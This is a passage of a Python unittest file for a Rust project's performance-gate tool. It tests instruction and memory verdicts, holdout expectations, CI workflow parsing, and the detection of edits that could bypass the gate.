        what MEMORY_ENV held."""
        path = os.path.join(self.dir.name, "cargo")
        with open(path, "w", encoding="utf-8") as f:
            f.write(textwrap.dedent(f"""\
                #!/bin/sh
                out="$CARGO_TARGET_DIR/release/examples"
                mkdir -p "$out"
                echo "memory=${{{gate.MEMORY_ENV}:-}} $*" > "$out/gate"
                """))
        os.chmod(path, 0o755)
        return path

    def test_the_old_base_program_is_the_example_alone_built_again(self):
        cargo, target = self.cargo(), os.path.join(self.dir.name, "target")
        quiet = lambda m: None
        common = f"--locked --release -p fennec-http --example gate --features {gate.FEATURES}"
        cfg = f"-- --cfg {gate.OLD_BASE_CFG} --check-cfg cfg({gate.OLD_BASE_CFG})"
        counted, read = gate.build_side(self.dir.name, None, target, cargo, quiet, True, old_base=True)
        for path, said in ((read, f"memory=1 rustc {common} {cfg}"), (counted, f"memory= rustc {common} {cfg}")):
            with open(path, encoding="utf-8") as f:
                self.assertEqual(f.read().strip(), said, path)
        # The whole program's build, every pull request's, as it was.
        whole = gate.build(self.dir.name, None, target, cargo, quiet)
        with open(whole, encoding="utf-8") as f:
            self.assertEqual(f.read().strip(), f"memory= build {common}")

    def test_a_table_whose_entries_carry_the_cfg_is_read_whole(self):
        lines = GATE_RS.replace('    ("gone"', f'    #[cfg(not({gate.OLD_BASE_CFG}))]\n    ("gone"')
        self.assertEqual(gate.workload_names(lines), Names.NAMES)
        # This tree's program, read as a base's checker reads it: the
        # workloads under the cfg are listed with the rest.
        with open(os.path.join(gate.ROOT, gate.PROGRAM), encoding="utf-8") as f:
            names = gate.workload_names(f.read())
        self.assertLessEqual({"repl-land", "repl-send", "core-put"}, set(names))


class Controls(unittest.TestCase):
    """The base held to itself, round after round: a workload moving 0.2%
    or more in any round fails the verdict unless held out by name with
    its reason, a round missing fails it, and an index's memory must read
    the same in every run of every round."""

    def rounds(self, *deltas):
        return {f"round-{i}.json": results(a=d) for i, d in enumerate(deltas, 1)}

    def test_every_round_within_the_bar_passes(self):
        lines, failed = gate.control_judged(self.rounds(0.0, 0.001, -0.0019), {}, 3)
        self.assertFalse(failed, lines)
        self.assertIn("| a | 3 | -0.190% |", "\n".join(lines))

    def test_a_round_past_the_bar_either_way_fails_unless_held_out(self):
        # Fails where the bar reads the widest move up alone, or the median.
        for d in (0.0025, -0.0025):
            with self.subTest(d):
                lines, failed = gate.control_judged(self.rounds(0.0, d, 0.0), {}, 3)
                self.assertTrue(failed)
                self.assertIn("FAILED: moved 0.2% or more", "\n".join(lines))
        why = "its facet walks a table its keys lay out, which the seed draws"
        lines, failed = gate.control_judged(self.rounds(0.0, 0.0025, 0.0), {}, 3, {"a": why})
        self.assertFalse(failed)
        self.assertIn(f"held out: {why}", "\n".join(lines))

    def test_a_round_missing_fails(self):
        _, failed = gate.control_judged(self.rounds(0.0, 0.0), {}, 3)
        self.assertTrue(failed)

    def test_every_index_the_same_to_the_byte(self):
        same = {"m-1.json": memory_results(), "m-2.json": memory_results()}
        lines, failed = gate.control_judged(self.rounds(0.0), same, 1)
        self.assertFalse(failed, lines)
        self.assertIn("| x | 12 | 1,000,000 | 1,000,000 | the same to the byte |", "\n".join(lines))
        moved = memory_results()
        moved["indexes"]["x"]["head"][2]["live"] += 8
        lines, failed = gate.control_judged(self.rounds(0.0), {"m-1.json": memory_results(), "m-2.json": moved}, 1)
        self.assertTrue(failed)
        self.assertIn("FAILED: the runs differ: 1,000,000 / 1,000,000, 1,000,000 / 1,000,008", "\n".join(lines))
        short = memory_results()
        short["indexes"]["y"]["base"].pop()
        self.assertTrue(gate.control_judged(self.rounds(0.0), {"m.json": short}, 1)[1])

    def test_the_command_reads_a_directory_of_rounds(self):
        with tempfile.TemporaryDirectory() as d:
            for i, res in enumerate([results(), results(a=0.001)], 1):
                os.makedirs(os.path.join(d, f"job-{i}"))
                res = dict(res, memory=memory_results())
                with open(os.path.join(d, f"job-{i}", f"round-{i}.json"), "w", encoding="utf-8") as f:
                    json.dump(res, f)
                with open(os.path.join(d, f"job-{i}", f"cpu-{i}.txt"), "w", encoding="utf-8") as f:
                    f.write("Model name:  Neoverse-N2\nCPU part\t: 0xd49\n")
            summary = os.path.join(d, "summary.md")
            with contextlib.redirect_stdout(io.StringIO()):
                self.assertEqual(gate.main(["control", d, "--rounds", "2", "--summary", summary]), 0)
                self.assertEqual(gate.main(["control", d, "--rounds", "3"]), 1)
            with open(summary, encoding="utf-8") as f:
                text = f.read()
            self.assertIn("2 rounds, 2 memory readings, 2 jobs; their processors: `0xd49`, `Neoverse-N2`.", text)


WAKE = "policy line 4: `wake` is none of read, read(<fields>), insert"


def unrun(res, name, error=f'called `Result::unwrap()` on an `Err` value: "{WAKE}"'):
    """`res` with workload `name` not run by the base, which said `error`."""
    res["workloads"][name]["base"] = []
    res["workloads"][name]["base_error"] = error
    return res


class Holdout(unittest.TestCase):
    """A replayed pair's verdict: the workloads its base cannot run named
    with their error's words, the workloads that fail named with their
    metrics, and the job as expected only when exactly those fail."""

    NAMES = {"a": 1_000, "b": 1_000}

    def judged(self, res, cannot_run=None):
        rows, failed = gate.judge(res, [], base_names=self.NAMES, cannot_run=cannot_run)
        return rows, failed, {r[0]: r[5] for r in rows}

    def test_a_workload_named_that_the_base_could_not_run_is_held_to_nothing(self):
        rows, failed, v = self.judged(unrun(results(), "a"), {"a": "`wake` is none of"})
        self.assertFalse(failed, v)
        self.assertTrue(v["a"].startswith("the base cannot run it"), v)
        self.assertEqual(gate.failing(rows), {})

    def test_a_workload_named_that_the_base_ran_fails(self):
        rows, failed, v = self.judged(results(), {"a": "`wake` is none of"})
        self.assertTrue(failed)
        self.assertIn("the base ran it", v["a"])
        self.assertEqual(gate.failing(rows), {"a": {"other"}})

    def test_a_workload_named_that_the_base_did_not_run_for_another_reason_fails(self):
        res = unrun(results(), "a", "a: exit 101\nthread 'main' panicked at index out of bounds")
        rows, failed, v = self.judged(res, {"a": "`wake` is none of"})
        self.assertTrue(failed)
        self.assertIn("not the one named", v["a"])
        self.assertEqual(gate.failing(rows), {"a": {"other"}})

    def test_a_workload_named_that_this_tree_ran_fewer_times_fails(self):
        res = unrun(results(), "a")
        res["workloads"]["a"]["head"] = res["workloads"]["a"]["head"][:4]
        rows, failed, v = self.judged(res, {"a": "`wake` is none of"})
        self.assertTrue(failed)
        self.assertIn("fewer than 5 times", v["a"])
        self.assertEqual(gate.failing(rows), {"a": {"other"}})

    def test_a_workload_the_base_did_not_run_and_none_named_fails(self):
        res = unrun(unrun(results(), "a"), "b")
        rows, failed, v = self.judged(res, {"a": "`wake` is none of"})
        self.assertTrue(failed)
        self.assertTrue(v["a"].startswith("the base cannot run it"), v)
        self.assertIn("did not run it", v["b"])
        self.assertEqual(gate.failing(rows), {"b": {"other"}})

    def test_a_workload_named_that_none_is_is_refused(self):
        with self.assertRaises(ValueError):
            gate.judge(results(), [], base_names=self.NAMES, cannot_run={"nothing": "why"})

    def test_failing_reads_each_metric_and_every_other_failure(self):
        res = tallied(with_heaps(results(a=0.02, b=0.02, c=0.0, d=0.02, e=0.0)), "b", 500_000, 510_000)
        res = tallied(res, "c", 500_000, 510_000)
        res["workloads"]["e"]["head"] = []
        res["workloads"]["e"]["heap"]["head"] = []
        rows, _ = gate.judge(res, [entry("d", most="+2.5%")], base_names={**self.NAMES, "gone": 20})
        self.assertEqual(
            gate.failing(rows),
            {"a": {"instructions"}, "b": {"instructions", "bytes"}, "c": {"bytes"}, "e": {"other"}, "gone": {"other"}},
        )
        res = results()
        res["workloads"]["a"]["head"] = res["workloads"]["a"]["head"][:3]
        self.assertEqual(gate.failing(gate.judge(res, [])[0]), {"a": {"other"}})

    def test_an_expectation_is_pass_or_workloads_and_their_metrics(self):
        both, i, b, none = {"instructions", "bytes"}, {"instructions"}, {"bytes"}, set()
        self.assertEqual(gate.expected_of("pass"), {})
        self.assertEqual(gate.expected_of(" pass\n"), {})
        self.assertEqual(
            gate.expected_of("a:both b:bytes,\n c:instructions"),
            {"a": (both, none), "b": (b, none), "c": (i, none)},
        )
        self.assertEqual(
            gate.expected_of("a:bytes+instructions? b:instructions? c:both? d:instructions+bytes"),
            {"a": (b, i), "b": (none, i), "c": (none, both), "d": (both, none)},
        )
        for bad in (
            "", "fail", "a", "a:", ":both", "a:cycles", "a:Bytes", "a:both a:bytes", "pass a:both",
            "a:?", "a:bytes+", "a:+bytes", "a:bytes+bytes?", "a:both+bytes", "a:bytes??", "a:bytes?+both",
        ):
            with self.subTest(text=bad), self.assertRaises(ValueError):
                gate.expected_of(bad)

    def test_an_expectation_is_said_as_it_is_spelt(self):
        for text in ("a:both b:bytes+instructions? c:instructions?", "a:both? b:bytes"):
            with self.subTest(text=text):
                said = gate.expected_said(gate.expected_of(text))
                self.assertEqual(said, ", ".join(f"`{n}` {m}" for n, m in (t.split(":") for t in text.split())))
        self.assertEqual(gate.expected_said(gate.expected_of("pass")), "none")

    def test_workloads_the_base_cannot_run_are_named_with_their_errors_words(self):
        self.assertEqual(gate.cannot_run_of(""), {})
        self.assertEqual(gate.cannot_run_of("  "), {})
        self.assertEqual(gate.cannot_run_of("a,b=`wake` is none of"), {"a": "`wake` is none of", "b": "`wake` is none of"})
        self.assertEqual(gate.cannot_run_of("a = x = y, as its error says"), {"a": "x = y, as its error says"})
        # Too few words to tell one error from another: `panicked` is in
        # every panic's.
        self.assertEqual(gate.cannot_run_of("a=" + "w" * gate.WHY_AT_LEAST), {"a": "w" * gate.WHY_AT_LEAST})
        for bad in ("a", "a=", "=why", " , =why", "a = x = y", "a=panicked", "a= " + "w" * (gate.WHY_AT_LEAST - 1) + " "):
            with self.subTest(text=bad), self.assertRaises(ValueError):
                gate.cannot_run_of(bad)

    def test_exactly_the_named_failures_are_as_expected(self):
        rows, _ = gate.judge(tallied(with_heaps(results(a=0.02)), "b", 500_000, 510_000), [])
        self.assertEqual(gate.unexpected(rows, gate.expected_of("a:instructions b:bytes")), [])
        for expected in (
            "pass",  # two failed
            "a:instructions",  # one fewer
            "a:instructions b:bytes c:bytes",  # one more
            "a:both b:bytes",  # a's bytes did not fail
            "a:instructions b:instructions",  # b failed by another metric
        ):
            with self.subTest(expected=expected):
                self.assertTrue(gate.unexpected(rows, gate.expected_of(expected)))

    def test_a_metric_that_may_fail_may_fail_or_not(self):
        # `a` fails by instructions alone, `b` by both, `c` by nothing.
        res = tallied(with_heaps(results(a=0.02, b=0.02, c=0.0)), "b", 500_000, 510_000)
        rows, _ = gate.judge(res, [])
        self.assertEqual(gate.failing(rows), {"a": {"instructions"}, "b": {"instructions", "bytes"}})
        for expected in (
            "a:instructions b:both",  # as it failed
            "a:instructions+bytes? b:both",  # an optional metric not failing
            "a:instructions b:instructions+bytes?",  # an optional metric failing
            "a:instructions b:both?",  # both optional, both failing
            "a:instructions? b:both c:instructions?",  # a workload that may fail, failing or passing
            "a:both? b:both? c:both?",
        ):
            with self.subTest(expected=expected):
                self.assertEqual(gate.unexpected(rows, gate.expected_of(expected)), [])
        for expected in (
            "a:instructions b:bytes+instructions? c:bytes",  # the required one not failing: `c`
            "a:bytes+instructions? b:both",  # the required one not failing: `a`'s bytes
            "a:instructions b:bytes",  # one unnamed failing: `b`'s instructions
            "a:instructions?",  # an unnamed workload failing: `b`
            "b:both c:instructions?",  # an unnamed workload failing: `a`
        ):
            with self.subTest(expected=expected):
                self.assertTrue(gate.unexpected(rows, gate.expected_of(expected)))
        self.assertEqual(
            gate.unexpected(rows, gate.expected_of("a:bytes+instructions? b:both")),
            ["`a`: expected to fail by bytes (maybe instructions), failed by instructions"],
        )

    def test_a_failure_of_no_metric_is_never_as_expected(self):
        rows, _ = gate.judge(unrun(results(a=0.02), "b"), [], base_names=self.NAMES)
        for expected in ("a:instructions", "a:instructions b:both", "a:instructions b:both?"):
            with self.subTest(expected=expected):
                self.assertTrue(gate.unexpected(rows, gate.expected_of(expected)))


class HoldoutCheck(unittest.TestCase):
    """`check --expect --cannot-run`: the holdout's step, its exit 0 only as
    expected."""

    setUp = Reading.setUp
    write = Reading.write
    run_check = Reading.run_check

    def holdout(self, res, expect, *cannot_run):
        program = self.write("gate.rs", GATE_RS.replace('    ("gone", 20, core_gone),\n', ""))
        more = ["--base-program", program, "--expect", expect]
        for text in cannot_run:
            more += ["--cannot-run", text]
        return self.run_check(res, [], [], more)

    def test_a_pair_failing_as_named_is_as_expected(self):
        code, summary = self.holdout(results(a=0.02), "a:instructions")
        self.assertEqual(code, 0, summary)
        self.assertIn("**As expected**: failed, `a` instructions.", summary)

    def test_a_pair_failing_otherwise_is_not(self):
        code, summary = self.holdout(results(a=0.02, b=0.02), "a:instructions")
        self.assertEqual(code, 1)
        self.assertIn("**Not as expected**", summary)
        self.assertIn("`b`: expected to fail by nothing, failed by instructions", summary)
        code, _ = self.holdout(results(), "a:instructions")
        self.assertEqual(code, 1)

    def test_a_metric_that_may_fail_is_read_from_the_command_line(self):
        res = tallied(with_heaps(results(a=0.02)), "b", 500_000, 510_000)
        code, summary = self.holdout(res, "a:instructions+bytes? b:bytes")
        self.assertEqual(code, 0, summary)
        self.assertIn("**As expected**: failed, `a` instructions, `b` bytes.", summary)
        code, summary = self.holdout(res, "a:instructions b:bytes+instructions")
        self.assertEqual(code, 1)
        self.assertIn("`b`: expected to fail by bytes and instructions, failed by bytes", summary)

    def test_pass_is_no_workload_failing(self):
        self.assertEqual(self.holdout(results(), "pass")[0], 0)
        self.assertEqual(self.holdout(results(a=0.02), "pass")[0], 1)

    def test_a_workload_the_base_cannot_run_is_named_or_fails(self):
        res = unrun(results(), "a")
        self.assertEqual(self.holdout(res, "pass", "a=`wake` is none of")[0], 0)
        self.assertEqual(self.holdout(res, "pass", "")[0], 1)
        self.assertEqual(self.holdout(res, "pass", "a=no such statement")[0], 1)
        self.assertEqual(self.holdout(results(), "pass", "a=`wake` is none of")[0], 1)
        code, summary = self.holdout(res, "pass", "a=`wake`")
        self.assertEqual(code, 1)
        self.assertIn("characters at the least", summary)

    def test_an_expectation_left_empty_is_refused(self):
        code, summary = self.holdout(results(), "")
        self.assertEqual(code, 1)
        self.assertIn("refused", summary)

    def test_the_holdouts_metrics_are_the_instructions_alone(self):
        # The I/O counts joined the checker's metrics in the same merge that
        # brought the holdout: `both` stays instructions and bytes, and no
        # pair expects an I/O count.
        both = frozenset(gate.INSTRUCTION_METRICS)
        self.assertEqual(gate.expected_of("a:both"), {"a": (both, frozenset())})
        self.assertEqual(gate.failures_said({"a": set(both)}), "`a` both")
        self.assertEqual(gate.expected_said({"a": (both, frozenset())}), "`a` both")
        for bad in ("a:fsyncs", "a:bytes+written"):
            with self.subTest(bad), self.assertRaises(ValueError):
                gate.expected_of(bad)
        rows, _ = gate.judge(tallied(with_heaps(results(a=0.02)), "a", 500_000, 510_000))
        self.assertEqual(gate.failing(rows), {"a": set(both)})

    def test_io_results_refuse_the_holdouts_options(self):
        # The holdout replays instructions: an I/O count is held to the
        # base's to the call, and a pair's expectation stands for nothing in
        # its place -- said, not passed over.
        for more in (["--expect", "pass"], ["--cannot-run", "io-put=the base's own error words"]):
            with self.subTest(more):
                code, summary = self.run_check(io_results(), [], [], more)
                self.assertEqual(code, 1)
                self.assertIn("refused its input", summary)
                self.assertIn("judge instruction results", summary)


class CheckArgs(unittest.TestCase):
    """`run` and `io` judge through `check_args`, which makes the check's
    arguments as its command line does: an option added to the check is
    one neither can leave out."""

    setUp = Reading.setUp
    write = Reading.write

    def test_every_option_of_the_command_line_is_there(self):
        seen = []
        real = gate.check
        gate.check = seen.append
        try:
            gate.main(["check", "r.json"])
        finally:
            gate.check = real
        cli = {k: v for k, v in vars(seen[0]).items() if k != "command"}
        self.assertEqual(vars(gate.check_args("r.json")), cli)
        self.assertIn("expect", cli)
        self.assertIn("cannot_run", cli)

    def test_given_options_are_set_and_unknown_ones_refused(self):
        ns = gate.check_args("-r.json", summary="s.md", accepted_base="b.py")
        self.assertEqual((ns.results, ns.summary, ns.accepted_base, ns.expect), ("-r.json", "s.md", "b.py", None))
        with self.assertRaises(TypeError):
            gate.check_args("r.json", expected="pass")

    def test_run_and_io_judge_through_it(self):
        for f in (gate.run, gate.io):
            with self.subTest(f.__name__):
                source = inspect.getsource(f)
                self.assertIn("check(check_args(", source)
                self.assertNotIn("Namespace(", source)

    def test_io_results_are_judged_as_io_judges_them(self):
        # What `make perf-gate-io` does once it has counted: before the
        # merge's fix, a namespace without the holdout's options, which the
        # check read and died on.
        path = self.write("io.json", json.dumps(io_results()))
        with contextlib.redirect_stdout(io.StringIO()):
            code = gate.check(gate.check_args(path, accepted_from=self.write("pr.py", checker([]))))
        self.assertEqual(code, 0)


class Reaches(unittest.TestCase):
    """What the job counts: everything but what no build reads, so a place a
    build reads is counted before anyone lists it."""

    def test_what_no_build_reads_is_not_counted(self):
        for paths in (
            ["site/content/docs/index.html"],
            ["docs/design/benchmarks.md", "README.md", "crates/fennec-core/CLAUDE.md"],
            ["integrations/python/fennec.py", "web/fennec.js", "studio/app.js", "deploy/region.yml"],
        ):
            with self.subTest(paths=paths):
                self.assertFalse(gate.reaches(paths))

    def test_anything_else_is(self):
        for paths in (
            ["Cargo.toml"],
            [".cargo/config.toml"],
            ["rust-toolchain.toml"],
            ["Cargo.lock"],
            ["crates/fennec-core/src/engine.rs"],
            ["tools/perf_gate.py"],
            [".github/workflows/ci.yml"],
            ["Makefile"],
            ["docs/design/benchmarks.md", "Cargo.toml"],
            ["sitemap/x.rs"],
            [],
        ):
            with self.subTest(paths=paths):
                self.assertTrue(gate.reaches(paths))


CI = """name: ci
on:
  pull_request:

jobs:
  fmt:
    runs-on: ubuntu-latest
    steps:
      - run: cargo fmt --all --check

  # The count.
  perf-count:
    name: perf (count)
    steps:
      - run: python3 tools/perf_gate.py run --base HEAD^1

  perf:
    name: perf (instructions)
    needs: perf-count
    steps:
      # The judgement.
      - run: python3 tools/perf_gate.py check results.json

  test:
    steps:
      - run: make test
"""


class Workflow(unittest.TestCase):
    def test_the_perf_jobs_are_read_by_their_lines(self):
        jobs = gate.jobs_of(CI)
        self.assertEqual(set(jobs), {"perf-count", "perf"})
        self.assertIn("run --base HEAD^1", jobs["perf-count"])
        self.assertNotIn("make test", jobs["perf"])
        self.assertNotIn("The judgement", jobs["perf"])

    def test_a_comment_is_no_edit_and_a_step_is(self):
        self.assertEqual(gate.jobs_of(CI), gate.jobs_of(CI.replace("# The judgement.", "# Judged.")))
        edited = CI.replace("check results.json", "check results.json || true")
        self.assertNotEqual(gate.jobs_of(CI)["perf"], gate.jobs_of(edited)["perf"])
        renamed = gate.jobs_of(CI.replace("  perf:\n", "  perf-judge:\n"))
        self.assertNotIn("perf", renamed)

    # Snippets whose comments and blank lines a reader of lines gets wrong:
    # each holds a `#` or a blank line that is a scalar's own, or a comment
    # beside one. Ruby's YAML reads each the same with its comments taken
    # out (checked by hand), and so does workflow_check's reader, which the
    # tests below hold `yaml_lines` to.
    SNIPPETS = {
        "a double-quoted scalar's lines": 'a: "x\n# not a comment\n\n  y" # c\nb: 1\n',
        "a single-quoted scalar's lines": "a: 'it''s\n  # still text\n  end'\nb: 2\n",
        "a plain scalar's blank line": "a: echo one\n\n  rm two\nb: 3\n",
        "a blank line between keys": "a: one\n\nb: 4\n",
        "a block scalar's comment and blank lines": "a: |\n  # script comment\n\n  echo x\n\n# yaml comment\nb: 5\n",
        "a folded block": "a: >-\n  one\n\n  two\nb: 6\n",
        "a block's indentation": "a: |2\n    indented\n  base\nb: 7\n",
        "a sequence's block": "s:\n  - |\n    # in\n    x\n  - y # c\n",
        "a step's run and its shell": "steps:\n  - run: |\n      # in\n      echo\n    shell: bash # c\n  - name: n\n",
        "a block on the next line": "a:\n  |\n  # text\n  more\nb: 8\n",
        "flow over lines": "a: [x, # c\n  y,\n\n  z]\nb: {k: v, # c\n  l: 'w # x'}\n",
        "a # inside a scalar": "a: b#c\nd: e #f\n'k#': \"v #w\" # x\n",
        "a plain entry's next line": "s:\n  - one\n\n    two\n  - three\n",
        "an if over lines": "jobs:\n  x:\n    if: a ==\n\n      b\n    runs-on: u\n",
        "a block's trailing spaces": "a: x   \nb: |\n  echo y \\ \n",
        "an escaped quote": 'a: "x\\" # y"\nb: "z\\\\" # w\n',
    }

    def test_its_lines_read_every_workflow_as_yaml_does(self):
        # Comments taken out as `yaml_lines` takes them, each workflow of the
        # repository and each snippet reads as the same document: no line
        # of a scalar, a `#` or a blank one, is taken for a comment -- an
        # edit there would otherwise pass unnamed.
        spec_ = importlib.util.spec_from_file_location("workflow_check", os.path.join(HERE, "workflow_check.py"))
        wc = importlib.util.module_from_spec(spec_)
        spec_.loader.exec_module(wc)
        root = os.path.join(os.path.dirname(HERE), gate.WORKFLOWS)
        texts = {}
        for name in sorted(os.listdir(root)):
            with open(os.path.join(root, name), encoding="utf-8") as f:
                texts[name] = f.read()
        self.assertIn("ci.yml", texts)
        for name, text in {**texts, **self.SNIPPETS}.items():
            with self.subTest(name):
                lines, aliases = gate.yaml_lines(text)
                kept = "\n".join(line for line, _ in lines) + "\n"
                self.assertEqual(wc.read(kept), wc.read(text))
                self.assertEqual(aliases, set())
                if name in texts:
                    self.assertLess(len(lines), len(text.splitlines()))
        # And a reader of lines that drops every `#` line and blank one,
        # and cuts a line at ` #`, reads all but two of the snippets
        # otherwise: the test tells it from YAML's reading.
        naive = 0
        for text in self.SNIPPETS.values():
            cut = "\n".join(re.sub(r"\s+#.*$", "", line).rstrip() for line in text.splitlines()
                            if line.strip() and not line.lstrip().startswith("#")) + "\n"
            try:
                naive += wc.read(cut) != wc.read(text)
            except wc.Unreadable:
                naive += 1
        self.assertEqual(naive, len(self.SNIPPETS) - 2)

    def test_a_comment_is_told_from_a_key_as_yaml_tells_it(self):
        lines, aliases = gate.yaml_lines(
            "on: # when\n  push:\n# the jobs\njobs:\n  a:\n    steps:\n      - run: |\n          # a script's\n"
            "          echo '#x'\n        env:\n          X: 'y # z' # said\n      - uses: o/a@0123 # v1.2.3\n"
            "  b: {name: 'perf (count)'}\nanchored: &x 1\nread: *x\n"
        )
        self.assertEqual([line for line, _ in lines], [
            "on:", "  push:", "jobs:", "  a:", "    steps:", "      - run: |", "          # a script's",
            "          echo '#x'", "        env:", "          X: 'y # z'", "      - uses: o/a@0123",
            "  b: {name: 'perf (count)'}", "anchored: &x 1", "read: *x",
        ])
        self.assertEqual([kind for _, kind in lines][5:8], ["node", "scalar", "scalar"])
        self.assertEqual(aliases, {"x"})
        parts = gate.workflow_parts("\n".join(line for line, _ in lines))
        self.assertEqual(set(parts["keys"]), {"on", "jobs", "anchored", "read"})
        self.assertEqual(set(parts["jobs"]), {"a", "b"})
        self.assertEqual(parts["inline"], {"b"})
        self.assertEqual(gate.name_in(parts, "a"), (None, None))

    def test_a_jobs_needs_and_name_are_read_or_taken_as_any(self):
        needs = {
            "    needs: build\n    name: x": {"build"},
            "    needs: [build, 'test']": {"build", "test"},
            "    needs:\n      - build\n      - lint": {"build", "lint"},
            "    runs-on: u": set(),
            "    needs: [build,\n      test]": None,
            "    needs: ${{ x }}": None,
        }
        for lines, want in needs.items():
            with self.subTest(lines):
                self.assertEqual(gate.job_needs(lines), want)
        names = {
            "    name: perf (count)": "perf (count)",
            "    name: \"perf (instructions)\"": "perf (instructions)",
            "    name: 'it''s'": "it's",
            "    runs-on: u": "j",
            "    name: >-\n      perf": None,
            "    name: perf\n      (count)": None,
        }
        for lines, want in names.items():
            with self.subTest(lines):
                self.assertEqual(gate.job_name("j", lines), want)
        gate_names = {"perf (count)", "perf (instructions)", "perf", "perf-count"}
        for name, like in (("perf (instructions)", True), ("PERF (count)", True), ("${{ matrix.name }}", True),
                           ("perf (${{ matrix.x }})", True), (None, True), ("test (${{ matrix.os }})", False),
                           ("app on ${{ matrix.name }} (build)", False), ("holdout (${{ matrix.name }})", False)):
            with self.subTest(name):
                self.assertEqual(gate.named_like(name, gate_names), like)
        # A matrix written out bounds what `${{ matrix.<key> }}` can be:
        # release.yml's `${{ matrix.name }}` is one of its entries' names.
        matrix = ("    strategy:\n      matrix:\n        os: [ubuntu-latest, macos-latest]\n        include:\n"
                  "          - name: x86_64-linux\n            os: ubuntu-24.04\n"
                  "          - { name: aarch64-windows, os: windows-11-arm }\n          - \"perf (count)\"\n")
        values = gate.matrix_values(matrix)
        self.assertEqual(values, {"", "ubuntu-latest", "macos-latest", "x86_64-linux", "ubuntu-24.04",
                                  "aarch64-windows", "windows-11-arm", "perf (count)"})
        self.assertTrue(gate.named_like("${{ matrix.name }}", gate_names, values))
        self.assertFalse(gate.named_like("${{ matrix.name }}", gate_names, values - {"perf (count)"}))
        self.assertTrue(gate.named_like("${{ matrix.name }}${{ github.x }}", gate_names, values - {"perf (count)"}))
        self.assertEqual(gate.matrix_values("    runs-on: u"), {""})
        for unread in ("    strategy:\n      matrix: ${{ fromJSON(needs.a.outputs.m) }}",
                       "    strategy:\n      matrix:\n        name:\n          - perf\n            (count)",
                       "    strategy:\n      matrix:\n        include:\n          - { name: [a, b] }",
                       "    strategy: {matrix: {name: [perf]}}"):
            with self.subTest(unread):
                self.assertIsNone(gate.matrix_values(unread))


class Edits(unittest.TestCase):
    """The gate's own files a change edits, read off two commits of a
    repository of its own."""

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.addCleanup(setattr, gate, "ROOT", gate.ROOT)
        gate.ROOT = self.dir.name
        self.sh("init", "-q", "-b", "main")
        self.sh("config", "user.email", "gate@example.com")
        self.sh("config", "user.name", "gate")
        self.commit({gate.PROGRAM: GATE_RS, gate.CHECKER: checker([]), gate.WORKFLOW: CI, "README.md": "x\n"})
        self.base = self.sh("rev-parse", "HEAD")

    def sh(self, *args):
        return subprocess.run(
            ["git", *args], cwd=self.dir.name, capture_output=True, text=True, check=True
        ).stdout.strip()

    def commit(self, files):
        for path, text in files.items():
            full = os.path.join(self.dir.name, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as f:
                f.write(text)
        self.sh("add", "-A")
        self.sh("-c", "commit.gpgsign=false", "commit", "-q", "-m", "change")
        return self.sh("rev-parse", "HEAD")

    def test_a_change_beside_the_gate_names_nothing(self):
        head = self.commit({"README.md": "y\n", gate.WORKFLOW: CI.replace("# The judgement.", "# Judged.")})
        self.assertEqual(gate.gate_edits(self.base, head), [])

    def test_each_of_the_gates_files_is_named(self):
        head = self.commit({
            gate.PROGRAM: GATE_RS.replace("1_000, core_a", "100, core_a"),
            gate.CHECKER: checker([entry()]),
            gate.WORKFLOW: CI.replace("check results.json", "check results.json || true"),
        })
        notes = gate.gate_edits(self.base, head)
        text = "\n".join(notes)
        self.assertIn(gate.PROGRAM, text)
        self.assertIn(gate.CHECKER, text)
        self.assertIn("the `perf` job", text)
        self.assertIn("PERF_ACCEPTED gains an entry: `a`", text)
        self.assertNotIn("perf-count", text)

    def test_an_io_entrys_file_and_call_are_named_for_the_owner(self):
        e = io_entry(most="+499", file="io.fennec.sync", call="fsync")
        mid = self.commit({gate.CHECKER: checker([e])})
        gains = gate.gate_edits(self.base, mid)
        self.assertIn("PERF_ACCEPTED gains an entry: `io-put`, fsyncs of `io.fennec.sync` by fsync up to +499 -- "
                      + REASON, gains)
        head = self.commit({gate.CHECKER: checker([])})
        self.assertIn("PERF_ACCEPTED loses an entry, the list's history cut or an entry edited: `io-put`, fsyncs of "
                      "`io.fennec.sync` by fsync up to +499", gate.gate_edits(mid, head))

    def test_an_entry_removed_is_named(self):
        mid = self.commit({gate.CHECKER: checker([entry()])})
        head = self.commit({gate.CHECKER: checker([])})
        self.assertTrue(any("loses an entry" in n for n in gate.gate_edits(mid, head)))

    def test_a_job_renamed_is_named(self):
        head = self.commit({gate.WORKFLOW: CI.replace("  perf:\n", "  perf-judge:\n")})
        self.assertTrue(any("removed or renamed" in n for n in gate.gate_edits(self.base, head)))

    def test_the_workflow_outside_its_jobs_is_the_gates(self):
        # Each reaches every step of the gate's jobs without an edit of
        # their lines: BASH_ENV runs a script of the tree's before each
        # step's first command, a default shell is a program of its own,
        # and the rest decide what the jobs may do and whether they run.
        edits = {
            "env": CI.replace("jobs:\n", "env:\n  BASH_ENV: tools/x.sh\n\njobs:\n"),
            "defaults": CI.replace("jobs:\n", "defaults:\n  run:\n    shell: bash -c 'source tools/x.sh; bash {0}'\n\njobs:\n"),
            "permissions": CI.replace("jobs:\n", "permissions:\n  contents: write\n\njobs:\n"),
            "concurrency": CI.replace("jobs:\n", "concurrency:\n  group: x\n  cancel-in-progress: true\njobs:\n"),
            "on": CI.replace("  pull_request:\n", "  pull_request:\n    paths: [docs/**]\n"),
            "name": CI.replace("name: ci\n", "name: 'ci # not a comment'\n"),
        }
        for key, text in edits.items():
            with self.subTest(key):
                self.sh("reset", "-q", "--hard", self.base)
                notes = gate.gate_edits(self.base, self.commit({gate.WORKFLOW: text}))
                self.assertEqual(len(notes), 1, notes)
                self.assertIn(f"`{gate.WORKFLOW}` outside its `jobs:` is edited (`{key}`)", notes[0])
                self.assertIn("owner approves", notes[0])
        # Appended after the jobs, a key is the workflow's all the same.
        self.sh("reset", "-q", "--hard", self.base)
        notes = gate.gate_edits(self.base, self.commit({gate.WORKFLOW: CI + "env:\n  BASH_ENV: tools/x.sh\n"}))
        self.assertTrue(any("(`env`)" in n for n in notes), notes)

    def test_a_comment_or_another_jobs_line_is_not(self):
        # A comment outside the jobs, after a key or on a line of its own,
        # blank lines, and another job's step are none of the gate's.
        text = ("# The workflow.\n" + CI.replace("on:\n", "on: # when it runs\n\n")
                .replace("cargo fmt --all --check", "cargo fmt --all --check --verbose")
                .replace("make test", "make test-js"))
        head = self.commit({gate.WORKFLOW: text})
        self.assertEqual(gate.gate_edits(self.base, head), [])

